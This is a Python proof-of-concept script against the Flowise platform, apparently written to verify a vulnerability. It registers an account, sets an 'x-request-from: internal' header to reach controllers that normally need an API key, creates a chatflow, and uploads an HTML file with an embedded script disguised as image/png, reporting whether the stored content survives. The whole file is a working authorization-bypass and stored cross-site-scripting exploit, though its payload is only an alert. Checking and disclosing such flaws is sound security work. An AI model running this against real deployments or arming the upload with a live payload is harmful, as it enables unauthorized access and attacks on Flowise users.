import os
import sys
import uuid

import requests

BASE = os.environ.get("FLOWISE_BASE", "http://127.0.0.1:3000").rstrip("/")
PASSWORD = "Passw0rd!poc"
HTML = b"<html><body><script>alert(document.domain)</script></body></html>"


def main() -> None:
    email = f"poc-{uuid.uuid4().hex[:8]}@example.com"
    s = requests.Session()

    r = s.post(f"{BASE}/api/v1/account/register", json={
        "user": {"name": "poc", "email": email, "credential": PASSWORD},
        "organization": {}, "workspace": {}, "organizationUser": {},
        "workspaceUser": {}, "role": {},
    }, timeout=20)
    if r.status_code != 201:
        print("register failed:", r.status_code, r.text[:200])
        sys.exit(2)

    r = s.post(f"{BASE}/api/v1/auth/login",
               json={"email": email, "password": PASSWORD}, timeout=20)
    if r.status_code != 200:
        print("login failed:", r.status_code, r.text[:200])
        sys.exit(2)

    # The "internal" header path only checks the JWT cookie, so a normal user
    # can reach controllers that normally require an API key.
    s.headers["x-request-from"] = "internal"
    r = s.post(f"{BASE}/api/v1/chatflows", json={
        "name": "poc-flow",
        "flowData": '{"nodes":[],"edges":[]}',
        "deployed": False,
        "isPublic": False,
        "type": "CHATFLOW",
    }, timeout=20)
    if r.status_code not in (200, 201):
        print("chatflow failed:", r.status_code, r.text[:300])
        sys.exit(2)
    chatflow_id = r.json()["id"]

    chat_id = str(uuid.uuid4())
    r = s.post(
        f"{BASE}/api/v1/attachments/{chatflow_id}/{chat_id}",
        files={"files": ("poc.html", HTML, "image/png")},
        timeout=30,
    )
    if r.status_code != 200:
        print("upload failed:", r.status_code, r.text[:300])
        sys.exit(2)

    body = r.json()
    stored = body[0] if isinstance(body, list) and body else {}
    if stored.get("mimeType") == "image/png" and "<script>" in stored.get("content", ""):
        print("VULNERABLE: HTML uploaded and stored as image/png")
        print("  name:", stored.get("name"), "mimeType:", stored.get("mimeType"))
        print("  content:", stored.get("content")[:80])
    else:
        print("NOT VULNERABLE: upload rejected or normalised")
        print("  response:", body)


if __name__ == "__main__":
    main()
